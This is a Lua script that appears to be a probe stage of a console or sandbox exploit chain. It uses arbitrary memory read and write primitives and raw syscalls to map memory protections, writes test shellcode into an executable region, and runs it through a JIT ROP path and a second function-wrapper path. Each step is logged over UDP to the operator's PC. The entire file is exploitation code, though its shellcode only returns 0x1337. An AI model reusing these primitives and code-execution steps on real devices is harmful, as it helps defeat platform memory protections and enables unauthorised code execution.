local PC_IP = "${PC_IP}"
local function htons(p) return ((p << 8) | (p >> 8)) & 0xFFFF end
local function parse_ip_le(ip)
    local a,b,c,d = ip:match("(%d+)%.(%d+)%.(%d+)%.(%d+)")
    return (d<<24) | (c<<16) | (b<<8) | a
end
local log_sock = create_socket(AF_INET, SOCK_DGRAM, 0)
local log_addr = malloc(16)
write8(log_addr + 1, 2)
write16(log_addr + 2, htons(${LOG_PORT}))
write32(log_addr + 4, parse_ip_le(PC_IP))
local function logline(s)
    print(s)
    pcall(syscall.sendto, log_sock, s .. "\n", #s + 1, 0, log_addr, 16)
end
local function ev(c, extra)
    logline(string.format('{"probe":"p3","name":"exec","c":%q%s}', c, extra or ""))
end
local function errno_now()
    local e = -1
    pcall(function()
        local v = read64(libc_error())
        if v > 0 and v < 4096 then e = v end
    end)
    return e
end
local function rawsys(n, a, b, c, d)
    local f = func_wrap_with_rax(syscall.syscall_address, n)
    if d then return f(a, b, c, d) end
    if c then return f(a, b, c) end
    if b then return f(a, b) end
    if a then return f(a) end
    return f()
end
local outm = malloc(0x40)
local function pv(name, addr)
    memset(outm, 0, 0x40)
    local r = rawsys(0x223, addr, outm)
    if r ~= 0 then
        ev("pv_" .. name, string.format(',"addr":"0x%X","ret":%d,"errno":%d', addr, r, errno_now()))
        return -1
    end
    local s, e, p = read64(outm), read64(outm + 8), read32(outm + 16)
    ev("pv_" .. name, string.format(',"addr":"0x%X","start":"0x%X","end":"0x%X","prot":%d', addr, s, e, p))
    return p
end

-- where exactly is the EE program region writable / executable?
pv("EE", EE_PROG_BASE)
pv("EE_4000", EE_PROG_BASE + 0x4000)
pv("EE_8000", EE_PROG_BASE + 0x8000)
pv("EE_C000", EE_PROG_BASE + 0xC000)
pv("SHELLCODE", SHELLCODE_BASE)
pv("SCRATCH", SHELLCODE_SCRATCH)
pv("IPU", IPU_PROG_BASE)
ev("code_before", string.format(',"v":"0x%X"', read64(SHELLCODE_BASE)))

-- 1. write: mov eax, 0x1337 ; ret
ev("pre_write_shellcode")
write_shellcode(SHELLCODE_BASE, "b837130000c3")
ev("post_write_shellcode")
local back = read64(SHELLCODE_BASE)
ev("readback", string.format(',"v":"0x%X","expect":"0x%X"', back, 0xC300001337B8))

if back == 0xC300001337B8 then
    -- 2. call it synchronously through the JIT ROP path
    ev("pre_call_jit")
    local ok, res = pcall(function()
        local fn = jit_func_wrap(SHELLCODE_BASE)
        return fn()
    end)
    ev("post_call_jit", string.format(',"ok":%s,"ret":"0x%X"', tostring(ok), tonumber(res) or 0))

    -- 3. and through the masticore path
    ev("pre_call_func")
    local ok2, res2 = pcall(function()
        local fn = func_wrap(SHELLCODE_BASE)
        return fn()
    end)
    ev("post_call_func", string.format(',"ok":%s,"ret":"0x%X"', tostring(ok2), tonumber(res2) or 0))
else
    ev("write_mismatch")
end

ev("done")
